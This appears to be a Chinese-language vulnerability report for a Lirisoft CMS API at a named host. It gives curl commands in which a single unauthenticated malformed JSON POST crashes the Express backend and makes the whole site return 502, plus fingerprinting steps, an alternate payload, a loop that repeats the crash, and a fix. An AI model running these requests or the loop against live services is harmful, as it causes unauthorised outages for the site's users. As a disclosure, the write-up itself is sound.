# Lirisoft CMS API —— 畸形 JSON 体单包打崩上游 Express（整站 502）

## 结论

`api.lirisoft.com` 的单进程 Express 后端在 JSON 解析阶段崩溃：任何一条**未鉴权** POST 带畸形 JSON body
即可把上游进程打挂，nginx/1.28.0 对**全站**回 502 Bad Gateway，所有接口（含 `/api/health`）同时不可用。
进程由容器/进程管理器自动拉起，约 1–2 秒后恢复；恢复后同一输入变成正常的 400 `Invalid JSON payload`。

- 认证：无
- 频率限制：无（可反复触发）
- 包数：单包
- 影响面：整站可用性（短时），severity = low

## 前置条件

- 目标是该套 Lirisoft CMS API（判据见下）
- 部署形态为 **单进程 Express + nginx 反代**（多实例 PM2 cluster 会退化为部分请求 502）

指纹：

```bash
curl -sk --noproxy '*' -D - https://api.lirisoft.com/api/health
# 200 + {"status":"ok","timestamp":"..."}
# 响应头含 X-Powered-By: Express、Server: nginx/1.28.0
```

## 复现步骤（按顺序，每一步都要保存回显）

全程 `--noproxy '*'`（本机 HTTP 代理会截胡，拿到代理侧响应，结论全废）。

### 0) 基线阳性对照

```bash
T=https://api.lirisoft.com
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' $T/api/health
# 期望 200
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' $T/api/blogs
# 期望 200 + 万级字节
```

### 1) 畸形 JSON 体触发崩溃

```bash
curl -sk --noproxy '*' -X POST \
  -H 'Content-Type: application/json' \
  --data '{"title":' \
  -w '\n%{http_code} %{size_download}\n' \
  $T/api/blogs
```

实际回显：

```
HTTP/1.1 502 Bad Gateway
Content-Type: text/html
Content-Length: 157

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.28.0</center>
</body>
</html>
```

数组体同样有效，作备选载荷：

```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' \
  --data '[{"title":"a"}]' $T/api/blogs    # → 502
```

（注意用单引号原样送，别让 shell 把 `{"title":` 补成合法 JSON。）

### 2) 证明影响面是整站，不是单条路由

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' $T/api/blogs
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' $T/api/health
# 两者均 502
```

### 3) 证明是崩溃而不是策略性 502

```bash
sleep 2
curl -sk --noproxy '*' $T/api/health
# → 200 {"status":"ok","timestamp":"2026-11-02T14:0x:xx.xxxZ"}   进程被自动拉起

# 重放完全相同的畸形请求
curl -sk --noproxy '*' -X POST -H 'Content-Type: application/json' --data '{"title":' $T/api/blogs
# → 400  32B  {"error":"Invalid JSON payload"}
```

同一条输入先 502、后 400，只有「进程先死、再被拉活、这次由存活进程正常报错」能解释；
若只是 nginx 层面的瞬时错误，恢复后同一请求不会稳定变成业务侧 400。

### 4) 循环压测（可选）

```bash
while :; do
  curl -sk --noproxy '*' -o /dev/null -w '%{http_code} ' -X POST \
    -H 'Content-Type: application/json' --data '{"title":' $T/api/blogs
  sleep 2
done
# 每轮一次 502 即为一次成功打击
```

## 判据汇总

| 观察 | 判定 |
| --- | --- |
| `GET /api/health` 200 + `X-Powered-By: Express` | 同套系统，可打 |
| 畸形体 POST → 502 且页脚 `nginx/1.28.0`、体积约 157B | 网关侧上游不可达 |
| 同时刻 `/api/health`、`/api/blogs` 全部 502 | 整站影响，非单路由 |
| 2s 后 health 200，重放同输入得 400 "Invalid JSON payload" | 进程崩溃 + 自动拉起，成立 |
| 同刻正常请求 GET /api/blogs 200（阳性对照） | 排除站点本来就这样 |

## 失败/误判的常见原因

- **000 / 307 / 代理错误页**：漏了 `--noproxy '*'`。
- **打后直接 400**：进程还在启动中，或并发请求抢先；先确认 health 200 再重放。
- **502 但 health 仍 200**：多实例/PM2 cluster，只命中其一 → 属降级，不算整站。
- **502 后 >30s 不恢复**：进程未被拉起，后果比 low 更重，需人工确认。
- **缺「自恢复后 400」**：只看到一次 502 别急着下结论，可能只是网关抖动。

## 修复建议

在 `express.json()` 之前套一层 `try/catch`，或改用带 `strict`/`verify` 的解析器并把
SyntaxError 交给全局错误处理中间件（返回 400 而非进程退出）；生产用 PM2 cluster 或
多副本部署，保证单进程崩溃不放大成整站 502。